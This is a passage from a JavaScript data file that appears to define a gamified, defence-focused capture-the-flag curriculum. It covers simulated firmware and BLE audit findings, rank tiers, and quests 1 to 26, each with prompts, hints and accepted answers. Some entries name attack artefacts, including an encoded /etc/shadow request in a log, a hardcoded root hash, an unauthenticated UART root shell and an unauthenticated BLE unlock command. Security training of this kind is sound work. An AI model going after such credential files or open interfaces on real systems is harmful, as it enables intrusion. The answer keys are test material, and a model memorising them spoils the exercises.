      "0x120800  /etc/shadow.fw -> root:$1$legacy_md5_hardcoded_hash",
      "0x140020  UART_CONSOLE: baud=115200 root_shell=NO_AUTH  [CRITICAL — Disable UART root shell & lock JTAG/SWD fuses!]",
      "0x140100  NV_RAM_KEY (Hex): 46537b554152545f3131353230305f4c4f434b7d"
    ],
    "smartlock_ble.gatt": [
      "=== [IoT BLUETOOTH LOW ENERGY (BLE) GATT AUDIT :: smartlock_ble.gatt] ===",
      "Service UUID : 0xFF10 (Door Control Service)",
      "Char 0xFF11  : UNLOCK_CMD | Properties: WRITE_WITHOUT_RESPONSE | Auth: NONE (Unauthenticated Replay!)",
      "Char 0xFF12  : DEVICE_DIAG | Read Value (Base32): IZJXWQSMIVPUOQKUKRPUCVKUJB6Q====",
      "REMEDIATION  : Require LE Secure Connections bonding + challenge-response nonce + AES-CCM!"
    ]
  }
};
  global.FS_CTF_CURRICULUM_100 = {
  "version": "6.0.0",
  "totalQuests": 300,
  "totalXp": 82800,
  "liveActionCount": 140,
  "tierCounts": {
    "easy": 75,
    "normal": 87,
    "hard": 74,
    "elite": 64
  },
  "categoryCounts": {
    "Crypto": 57,
    "Web": 79,
    "Forensics": 51,
    "Misc": 67,
    "OSINT": 17,
    "Mobile & Hardware": 9,
    "Stego": 8,
    "Reversing": 5,
    "Pwn": 7
  },
  "categories": [
    {
      "id": "Web",
      "label": "Web",
      "desc": "Inspect HTTP headers, cookies, APIs, auth flows & patch web misconfigurations via curl, dirb & patch."
    },
    {
      "id": "Crypto",
      "label": "Crypto",
      "desc": "Analyze encodings, classical/modern ciphers, XOR streams, JWTs, HMACs & hashes offline via codec lab."
    },
    {
      "id": "Forensics",
      "label": "Forensics",
      "desc": "Investigate Linux logs, PCAP captures, memory/process anomalies, cron jobs & file headers."
    },
    {
      "id": "OSINT",
      "label": "OSINT",
      "desc": "Correlate authorized lab DNS zones, TLS certificates, WHOIS/ASN records & public commit metadata."
    },
    {
      "id": "Reversing",
      "label": "Reversing",
      "desc": "Analyze disassembly, pseudocode & obfuscated scripts via objdump, decompile & strings."
    },
    {
      "id": "Pwn",
      "label": "Pwn (Binary Defense)",
      "desc": "Audit binary mitigations (checksec: NX/PIE/Canary/RELRO), stack frame math & memory-safe hardening."
    },
    {
      "id": "Stego",
      "label": "Stego",
      "desc": "Recover hidden data inside EXIF metadata, PNG trailers, LSB planes, zero-width Unicode & audio headers."
    },
    {
      "id": "Misc",
      "label": "Misc",
      "desc": "Master CIDR subnetting, Linux permissions, process containment, firewall rules & VPN cyber-range ops."
    },
    {
      "id": "Mobile & Hardware",
      "label": "Mobile & Hardware",
      "desc": "Audit Android manifests, iOS plists, router firmware dumps, UART/JTAG locks & BLE services."
    }
  ],
  "beginnerPath": [
    "1. Verify your personal operator node (\"myip\") and unlock TerminalDeck User Clearance inside TTY0.",
    "2. Filter the 250-Quest Explorer by EASY difficulty and start with Web, Forensics, OSINT, and Misc.",
    "3. Keep an investigation log right inside TTY0 using \"notes add <observation>\" and \"notes\".",
    "4. Always inspect the sandbox artifacts FIRST (\"ls\", \"cat\", \"grep\", \"nmap\", \"dirb\", \"curl\", \"pcap\", \"dig\") before requesting \"hint\".",
    "5. For [⚡ LIVE ACTION] missions, execute the real defensive/operational command (chmod, kill -9, rm, ufw deny, patch, vpn-connect) directly — NO \"flag\" command required!",
    "6. Set up your Cyber-Range Lab VPN (\"vpn-guide\" -> \"vpn-gen\" -> \"vpn-connect wg0\") to unlock all 12 isolated 10.10.x.x Virtual Lab VMs.",
    "7. Level up from Easy into Medium/Normal, Hard & Elite — advancing into Crypto, Stego, Reversing, Pwn (Binary Defense) & Mobile/Hardware.",
    "8. ETHICAL RULE: Use security tools strictly inside authorized virtual labs or systems with explicit written permission."
  ],
  "tiers": {
    "easy": {
      "label": "EASY",
      "xp": 100,
      "reqRank": 0,
      "range": "75 Tasks"
    },
    "normal": {
      "label": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "range": "87 Tasks"
    },
    "hard": {
      "label": "HARD",
      "xp": 350,
      "reqRank": 4,
      "range": "74 Tasks"
    },
    "elite": {
      "label": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "range": "64 Tasks"
    }
  },
  "ranks": [
    {
      "rank": 0,
      "title": "RANK 0 // SECURITY TRAINEE",
      "minSolved": 0,
      "minXp": 0,
      "reqEasy": 0,
      "reqNormal": 0,
      "reqHard": 0,
      "reqElite": 0,
      "unlock": "PHASE 1: EASY Tier (75 hands-on tasks incl. Anti-Scam & Beginner Path) + 67 Crypto/Codec Tools + Virtual Linux Lab"
    },
    {
      "rank": 1,
      "title": "RANK 1 // TIER-1 SOC ANALYST",
      "minSolved": 30,
      "minXp": 3000,
      "reqEasy": 30,
      "reqNormal": 0,
      "reqHard": 0,
      "reqElite": 0,
      "unlock": "SOC Analyst Badge + Full Sandbox Evidence Vault + Lab VPN Tunnel Ready"
    },
    {
      "rank": 2,
      "title": "RANK 2 // CYBER FOUNDATIONS SPECIALIST",
      "minSolved": 75,
      "minXp": 7500,
      "reqEasy": 75,
      "reqNormal": 0,
      "reqHard": 0,
      "reqElite": 0,
      "unlock": "PHASE 2 UNLOCKED: NORMAL/MEDIUM Tier (87 tasks) + 12 VPN Cyber-Range VMs + National Portal Defense"
    },
    {
      "rank": 3,
      "title": "RANK 3 // NETWORK & WEB DEFENDER (MIRAGE)",
      "minSolved": 118,
      "minXp": 16100,
      "reqEasy": 75,
      "reqNormal": 43,
      "reqHard": 0,
      "reqElite": 0,
      "unlock": "SECTOR MIRAGE (V-Display, VPN/WG Lab Hub, CyberRange Lab v1.0, CyberBrowser v4.0, World Preview)"
    },
    {
      "rank": 4,
      "title": "RANK 4 // BLUE-TEAM SECURITY ENGINEER",
      "minSolved": 162,
      "minXp": 24900,
      "reqEasy": 75,
      "reqNormal": 87,
      "reqHard": 0,
      "reqElite": 0,
      "unlock": "PHASE 3 UNLOCKED: HARD Tier (74 tasks) + Ransomware Defense, CloudTrail, Reversing, Binary Defense & Mobile/HW"
    },
    {
      "rank": 5,
      "title": "RANK 5 // DFIR INCIDENT RESPONDER",
      "minSolved": 199,
      "minXp": 37850,
      "reqEasy": 75,
      "reqNormal": 87,
      "reqHard": 37,
      "reqElite": 0,
      "unlock": "DFIR Forensics, Ransomware Containment & Cloud Hardening Seal"
    },
    {
      "rank": 6,
      "title": "RANK 6 // SENIOR THREAT HUNTER",
      "minSolved": 236,
      "minXp": 50800,
      "reqEasy": 75,
      "reqNormal": 87,
      "reqHard": 74,
      "reqElite": 0,
      "unlock": "PHASE 4 UNLOCKED: ELITE Tier (64 Sovereign Defense & Apex Boss tasks across all 9 Categories)"
    },
    {
      "rank": 7,
      "title": "RANK 7 // ADVERSARY DEFENSE SPECIALIST",
      "minSolved": 257,
      "minXp": 61300,
      "reqEasy": 75,
      "reqNormal": 87,
      "reqHard": 74,
      "reqElite": 21,
      "unlock": "National Cyber-Defense & Adversary Containment Seal"
    },
    {
      "rank": 8,
      "title": "RANK 8 // PRINCIPAL SECURITY ARCHITECT",
      "minSolved": 279,
      "minXp": 72300,
      "reqEasy": 75,
      "reqNormal": 87,
      "reqHard": 74,
      "reqElite": 43,
      "unlock": "Zero-Trust Sovereign Infrastructure Architect Seal"
    },
    {
      "rank": 9,
      "title": "RANK 9 // CISO GRANDMASTER WHITE-HAT",
      "minSolved": 300,
      "minXp": 82800,
      "reqEasy": 75,
      "reqNormal": 87,
      "reqHard": 74,
      "reqElite": 64,
      "unlock": "ALL 300/300 CONQUERED — FULL UNRESTRICTED WORLD CYBER-INTEL UNLOCKED!"
    }
  ],
  "quests": [
    {
      "num": 1,
      "id": "CTF-001",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Intercepted Base64 Auth Header",
      "prompt": "[CRYPTO LAB] SOC Alert captured suspicious header \"X-Trace-Token: RlN7U0lHTkFMX0JSRUFDSH0=\". Decode it offline with \"b64dec\" (or open \"codec\") and submit the exact FS{...} flag.",
      "answers": [
        "fs{signal_breach}",
        "signal_breach"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: b64dec RlN7U0lHTkFMX0JSRUFDSH0=  then submit: flag FS{SIGNAL_BREACH}",
      "toolHint": "b64dec",
      "lesson": "Base64 is encoding, never encryption — decode intercepted tokens offline without leaking data to external sites."
    },
    {
      "num": 2,
      "id": "CTF-002",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "Hex-Encoded C2 Beacon Tag",
      "prompt": "[CRYPTO LAB] Firewall log captured hex payload: \"46537b5a45524f5f54525553545f30327d\". Convert the hexadecimal bytes to ASCII text using \"hex2txt\" and submit the flag.",
      "answers": [
        "fs{zero_trust_02}",
        "zero_trust_02"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: hex2txt <hex>  then submit: flag <decoded>",
      "toolHint": "hex2txt",
      "lesson": "Attackers hex-encode short beacon markers to evade naive ASCII string rules."
    },
    {
      "num": 3,
      "id": "CTF-003",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Web & Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Nginx Access Log Percent-Decode Hunt",
      "prompt": "[WEB FORENSICS] Inspect \"/var/log/nginx/access.log\" using \"cat /var/log/nginx/access.log\" — find the percent-encoded path on line 1 (\"%65%74%63%2F%73%68%61%64%6F%77\") and decode it via \"urldec\"!",
      "answers": [
        "etc/shadow",
        "/etc/shadow"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat /var/log/nginx/access.log -> urldec %65%74%63%2F%73%68%61%64%6F%77",
      "toolHint": "cat",
      "lesson": "Normalize URL percent-encoding before matching web logs against intrusion detection rules."
    },
    {
      "num": 4,
      "id": "CTF-004",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "ROT13 Phishing Dropper Note",
      "prompt": "[CRYPTO LAB] Analyst recovered obfuscated script note: \"SF{QRSRAQ_YVAHK_04}\". Decode this ROT13 payload offline via \"rot13\".",
      "answers": [
        "fs{defend_linux_04}",
        "defend_linux_04"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: rot13 <ciphertext>",
      "toolHint": "rot13",
      "lesson": "ROT13 shifts each Latin letter by 13 places; applying it twice restores the original plaintext."
    },
    {
      "num": 5,
      "id": "CTF-005",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Forensics",
      "domain": "Network Recon",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Live Stealth SSH Port Discovery",
      "prompt": "[LIVE RECON] An operator moved OpenSSH off its default port on workstation-01 & lab-vault-01. Run \"ss -tulnp\" (or \"cat /etc/ssh/sshd_config\") to discover the REAL stealth SSH listening port and its FS{...} audit token!",
      "answers": [
        "fs{socket_ssh_2294}",
        "fs{sshd_port_2294}",
        "2294"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: ss -tulnp  OR  cat /etc/ssh/sshd_config to find the hidden port & FS{...} flag!",
      "toolHint": "ss",
      "lesson": "Checking live listening sockets (\"ss -tulnp\") reveals real service ports instead of guessing defaults."
    },
    {
      "num": 6,
      "id": "CTF-006",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "VPN & Network",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "WireGuard Config Audit Extraction",
      "prompt": "[LIVE CONFIG AUDIT] Inspect \"/etc/wireguard/wg0.conf\" with \"cat /etc/wireguard/wg0.conf\" to audit the Cyber-Range peer endpoint and capture the hidden # AUDIT_FLAG=... embedded inside.",
      "answers": [
        "fs{wg_split_51820}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat /etc/wireguard/wg0.conf and read the # AUDIT_FLAG line.",
      "toolHint": "cat",
      "lesson": "Always audit WireGuard configs for strict split-tunnel AllowedIPs and private tunnel DNS."
    },
    {
      "num": 7,
      "id": "CTF-007",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Web Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Live HTTP Header Audit & HSTS Patch",
      "prompt": "[⚡ LIVE ACTION] Probe \"curl -i http://10.10.14.11/\" to inspect its response headers — Strict-Transport-Security is MISSING! Harden Nginx LIVE right now by running \"patch nginx hsts=on\" (auto-captures flag!).",
      "answers": [
        "fs{patch_nginx_hsts}",
        "hsts"
      ],
      "actionPatterns": [
        "^patch\\s+nginx\\s+hsts(=on)?$"
      ],
      "actionExample": "patch nginx hsts=on",
      "hint": "Step 1: curl -i http://10.10.14.11/  |  Step 2: Execute live command: patch nginx hsts=on",
      "toolHint": "patch",
      "lesson": "Enforcing HSTS (Strict-Transport-Security) stops SSL-stripping downgrade attacks at the browser level."
    },
    {
      "num": 8,
      "id": "CTF-008",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Web Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Live Content-Security-Policy Hardening",
      "prompt": "[⚡ LIVE ACTION] Audit \"/etc/nginx/nginx.conf\" via \"cat /etc/nginx/nginx.conf\" — XSS protection header CSP is missing! Deploy strict CSP LIVE using \"patch nginx csp=strict\" (no \"flag\" command needed!).",
      "answers": [
        "fs{patch_nginx_csp}",
        "csp"
      ],
      "actionPatterns": [
        "^patch\\s+nginx\\s+csp(=strict|=on)?$"
      ],
      "actionExample": "patch nginx csp=strict",
      "hint": "Step 1: cat /etc/nginx/nginx.conf  |  Step 2: Execute live command: patch nginx csp=strict",
      "toolHint": "patch",
      "lesson": "A strict Content-Security-Policy without unsafe-inline blocks injected XSS scripts automatically."
    },
    {
      "num": 9,
      "id": "CTF-009",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Linux Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Live Private SSH Key Permission Lock",
      "prompt": "[⚡ LIVE ACTION] OpenSSH rejected your analyst key because permissions are too open! Run \"ls -la ~/.ssh\" to see the exposed file, then lock it down LIVE with \"chmod <mode> ~/.ssh/id_ed25519\" so ONLY owner has rw-------!",
      "answers": [
        "fs{ssh_key_locked_600}"
      ],
      "actionPatterns": [
        "^chmod\\s+0?600\\s+(~|\\$home|/home/analyst)?/?\\.ssh/id_ed25519$"
      ],
      "actionExample": "chmod 600 ~/.ssh/id_ed25519",
      "hint": "Step 1: ls -la ~/.ssh  |  Step 2: Run live command: chmod 600 ~/.ssh/id_ed25519",
      "toolHint": "chmod",
      "lesson": "Running chmod 600 ~/.ssh/id_ed25519 prevents any other local user from reading your private SSH key."
    },
    {
      "num": 10,
      "id": "CTF-010",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Linux Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Live World-Writable Deploy Script Lock",
      "prompt": "[⚡ LIVE ACTION] Audit \"/home/analyst\" with \"ls -la ~\" — notice \"deploy.sh\" is mode 0777 (world-writable!). Lock it down LIVE to rwxr-xr-x using \"chmod <mode> ~/deploy.sh\"!",
      "answers": [
        "fs{deploy_script_755}"
      ],
      "actionPatterns": [
        "^chmod\\s+0?755\\s+(~|\\$home|/home/analyst)?/?deploy\\.sh$"
      ],
      "actionExample": "chmod 755 ~/deploy.sh",
      "hint": "Step 1: ls -la ~  |  Step 2: Run live command: chmod 755 ~/deploy.sh",
      "toolHint": "chmod",
      "lesson": "World-writable scripts (0777) enable instant local privilege escalation — lock executables to 0755."
    },
    {
      "num": 11,
      "id": "CTF-011",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Binary Telemetry Stream Recovery",
      "prompt": "[CRYPTO LAB] Sensor dump emitted 8-bit ASCII binary: \"01000110 01010011 01111011 01000010 01001001 01001110 01011111 01010011 01001111 01000011 00110010 00110100 01111101\". Convert this binary stream to text offline using \"bin2txt\".",
      "answers": [
        "fs{bin_soc24}",
        "bin_soc24"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: bin2txt <bits>",
      "toolHint": "bin2txt",
      "lesson": "Binary dumps appear in raw protocol captures and embedded firmware diagnostics."
    },
    {
      "num": 12,
      "id": "CTF-012",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "Atbash Mirror Cipher Recovery",
      "prompt": "[CRYPTO LAB] Incident note uses A<->Z mirror substitution: \"UH{ZGYZHS_DZOO}\". Decrypt the Atbash cipher using \"atbash\".",
      "answers": [
        "fs{atbash_wall}",
        "atbash_wall"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: atbash <ciphertext>",
      "toolHint": "atbash",
      "lesson": "Recognizing classical monoalphabetic substitutions accelerates rapid obfuscation triage."
    },
    {
      "num": 13,
      "id": "CTF-013",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Forensics",
      "domain": "Forensics & PCAP",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Live DNS Exfiltration PCAP Reconstruction",
      "prompt": "[FORENSICS LAB] Inspect the captured packet stream using \"pcap dns_exfil.pcap\"! Reassemble the 3 leftmost hex DNS labels (01 + 02 + 03) and decode them with \"hex2txt\" to capture the covert flag!",
      "answers": [
        "fs{dns_tunnel_53}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Step 1: pcap dns_exfil.pcap  |  Step 2: hex2txt 46537b444e535f54554e4e454c5f35337d",
      "toolHint": "pcap",
      "lesson": "Blocking direct outbound UDP/53 and monitoring high-entropy DNS labels stops covert DNS tunneling."
    },
    {
      "num": 14,
      "id": "CTF-014",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Forensics",
      "domain": "Forensics & PCAP",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "Live TLS 1.3 & JA4 Downgrade PCAP Hunt",
      "prompt": "[FORENSICS LAB] Inspect \"pcap tls_c2.pcap\" to catch a legacy TLS downgrade cipher alongside PQC handshakes — submit the exact FS{...} flag captured in the trace!",
      "answers": [
        "fs{tls13_pqc_ja4}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: pcap tls_c2.pcap and read the FLAG field.",
      "toolHint": "pcap",
      "lesson": "Enforcing TLS 1.3 + inspecting JA4 fingerprints exposes legacy RC4/CBC downgrade anomalies."
    },
    {
      "num": 15,
      "id": "CTF-015",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Web Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Live Anti-Clickjacking Framing Patch",
      "prompt": "[⚡ LIVE ACTION] Run \"curl -i http://10.10.14.11/\" — X-Frame-Options is missing, leaving login open to clickjacking! Harden Nginx LIVE via \"patch nginx xfo=deny\"!",
      "answers": [
        "fs{patch_nginx_xfo}"
      ],
      "actionPatterns": [
        "^patch\\s+nginx\\s+(xfo(=deny)?|frame-ancestors)$"
      ],
      "actionExample": "patch nginx xfo=deny",
      "hint": "Execute live command: patch nginx xfo=deny",
      "toolHint": "patch",
      "lesson": "Setting X-Frame-Options: DENY and CSP frame-ancestors 'none' kills invisible iframe clickjacking."
    },
    {
      "num": 16,
      "id": "CTF-016",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "OSINT",
      "domain": "OSINT & DNS",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "Live Passive DNS SPF Record Hunt",
      "prompt": "[OSINT LAB] Query the virtual domain \"mirage.fs.local\" using \"dig mirage.fs.local\" (or \"cat /lab/evidence/dns_zone.txt\") to verify its authorized mail sender SPF TXT record and extract its FS{...} flag!",
      "answers": [
        "fs{osint_spf_42}",
        "fs{spf_rec_42}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: dig mirage.fs.local  and read the SPF TXT line.",
      "toolHint": "dig",
      "lesson": "Inspecting SPF TXT records reveals authorized mail relays and spoofing gaps during domain OSINT."
    },
    {
      "num": 17,
      "id": "CTF-017",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "OSINT",
      "domain": "OSINT & DNS",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Live DKIM Ed25519 Selector Inspection",
      "prompt": "[OSINT LAB] Run \"dig mirage.fs.local\" and inspect the \"selector1._domainkey\" TXT record to verify cryptographic email signing and capture the FS{...} flag!",
      "answers": [
        "fs{osint_dkim_ed}",
        "fs{dkim_ed25519}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: dig mirage.fs.local  and inspect the DKIM TXT entry.",
      "toolHint": "dig",
      "lesson": "DKIM cryptographically binds headers and message bodies to the sending domain's DNS public key."
    },
    {
      "num": 18,
      "id": "CTF-018",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "OSINT",
      "domain": "OSINT & DNS",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "Live DMARC Reject Policy Verification",
      "prompt": "[OSINT LAB] Query \"dig mirage.fs.local\" and inspect \"_dmarc.mirage.fs.local\" to verify spoof-rejection enforcement and extract its FS{...} flag!",
      "answers": [
        "fs{osint_dmarc_rej}",
        "fs{dmarc_reject}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: dig mirage.fs.local  and inspect the _dmarc TXT record.",
      "toolHint": "dig",
      "lesson": "Publishing v=DMARC1; p=reject; prevents threat actors from spoofing your brand email domain."
    },
    {
      "num": 19,
      "id": "CTF-019",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Live SHA-256 Artifact Verification",
      "prompt": "[CRYPTO LAB] Compute the cryptographic digest of the evidence string \"fs-chain-2027\" using built-in \"hash fs-chain-2027\" and submit the first 10 lowercase hex characters!",
      "answers": [
        "ecf09e27f6",
        "ecf09e27f624b5b1bea3f8ceccd6829126526c4bdaff51949dbc7a60027ef2e2"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: hash fs-chain-2027  and submit the first 10 hex characters of SHA-256.",
      "toolHint": "hash",
      "lesson": "SHA-256 produces a deterministic 64-hex-character (256-bit) fingerprint for forensic evidence integrity."
    },
    {
      "num": 20,
      "id": "CTF-020",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "Reversed Malware C2 Domain Recovery",
      "prompt": "[CRYPTO LAB] Suspicious dropper hides a staging host backwards: \"}02_reppord_ver{sf\". Reverse it offline with \"rev\" to extract the flag!",
      "answers": [
        "fs{rev_dropper_20}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: rev <string>",
      "toolHint": "rev",
      "lesson": "String reversal is widely used in shell and PowerShell scripts to dodge static grep IOC scans."
    },
    {
      "num": 21,
      "id": "CTF-021",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Forensics",
      "domain": "Forensics & Incident Response",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Live Rogue Beacon Process Termination",
      "prompt": "[⚡ LIVE ACTION] Run \"ps aux\" right now to hunt an active cryptominer/C2 beacon burning 89% CPU on workstation-01! Terminate the malicious PID LIVE with \"kill -9 <pid>\"!",
      "answers": [
        "fs{beacon_pid_4821}"
      ],
      "actionPatterns": [
        "^kill\\s+(-9\\s+)?4821$"
      ],
      "actionExample": "kill -9 4821",
      "hint": "Step 1: ps aux  (spot PID 4821 .xmr_beacon)  |  Step 2: kill -9 4821",
      "toolHint": "kill",
      "lesson": "Hunting live process trees (\"ps aux\") and terminating active implants stops ongoing C2 exfiltration immediately."
    },
    {
      "num": 22,
      "id": "CTF-022",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Forensics & Firewall",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Live Attacker IP Firewall Block (auth.log)",
      "prompt": "[⚡ LIVE ACTION] Hunt the brute-force attacker IP inside \"/var/log/auth.log\" using \"grep Failed /var/log/auth.log\", then BLOCK that exact attacker IP LIVE using \"ufw deny from <ip>\" (or \"nft drop <ip>\")!",
      "answers": [
        "fs{auth_brute_185}"
      ],
      "actionPatterns": [
        "^(ufw\\s+deny\\s+(from\\s+)?|nft\\s+drop\\s+|block-ip\\s+|iptables\\s+.*-s\\s+)185\\.220\\.101\\.45\\b"
      ],
      "actionExample": "ufw deny from 185.220.101.45",
      "hint": "Step 1: grep Failed /var/log/auth.log  |  Step 2: ufw deny from 185.220.101.45",
      "toolHint": "ufw",
      "lesson": "Correlating auth.log brute-force bursts directly into UFW/nftables drop rules halts active credential stuffing."
    },
    {
      "num": 23,
      "id": "CTF-023",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Web Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Live Session Cookie HttpOnly Lock",
      "prompt": "[⚡ LIVE ACTION] Inspect \"curl -i http://10.10.14.11/\" — the Set-Cookie header for \"fs_sess\" is missing HttpOnly! Lock cookies LIVE by executing \"patch cookie httponly\"!",
      "answers": [
        "fs{patch_cookie_httponly}"
      ],
      "actionPatterns": [
        "^patch\\s+cookie\\s+httponly$"
      ],
      "actionExample": "patch cookie httponly",
      "hint": "Step 1: curl -i http://10.10.14.11/  |  Step 2: patch cookie httponly",
      "toolHint": "patch",
      "lesson": "HttpOnly blocks document.cookie JavaScript reads so XSS bugs cannot steal session tokens."
    },
    {
      "num": 24,
      "id": "CTF-024",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "Caesar Shift +5 Log Recovery",
      "prompt": "[CRYPTO LAB] SOC intercepted shifted alert tag: \"KX{GQZJ_YJFR_24}\". Shift backwards by 5 using \"caesar -5\" (or \"caesar-brute\") to capture the flag.",
      "answers": [
        "fs{blue_team_24}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: caesar -5 <text>",
      "toolHint": "caesar",
      "lesson": "Testing all 25 rotations cracks monoalphabetic Caesar shifts in milliseconds."
    },
    {
      "num": 25,
      "id": "CTF-025",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Forensics",
      "domain": "DFIR & Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Chained Virtual Artifact Unwrap (signal_01.hex)",
      "prompt": "[FORENSICS LAB] Inspect \"/lab/evidence/signal_01.hex\" using \"cat signal_01.hex\", unwrap Hex -> Base64 using \"hex2txt\" then \"b64dec\", and capture the flag!",
      "answers": [
        "fs{signal_breach}",
        "signal_breach"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: cat signal_01.hex -> hex2txt <hex> -> b64dec <b64>",
      "toolHint": "cat",
      "lesson": "Chained Hex + Base64 encoding is a real-world log & loader obfuscation pattern."
    },
    {
      "num": 26,
      "id": "CTF-026",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "Network Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "CIDR Broadcast Ceiling Hunt (/26)",
      "prompt": "[NETWORK LAB] Inspect \"cat waf_alert.log\" to find CONTAINED_SUBNET, then run \"cidr <subnet>\" to compute its exact IPv4 broadcast address!",
      "answers": [
        "192.168.40.127"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat waf_alert.log -> cidr 192.168.40.64/26",
      "toolHint": "cidr",
      "lesson": "Accurate CIDR boundary calculation prevents accidentally blocking neighboring production ranges."
    },
    {
      "num": 27,
      "id": "CTF-027",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "Network Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "DMZ Subnet Usable Host Count (/28)",
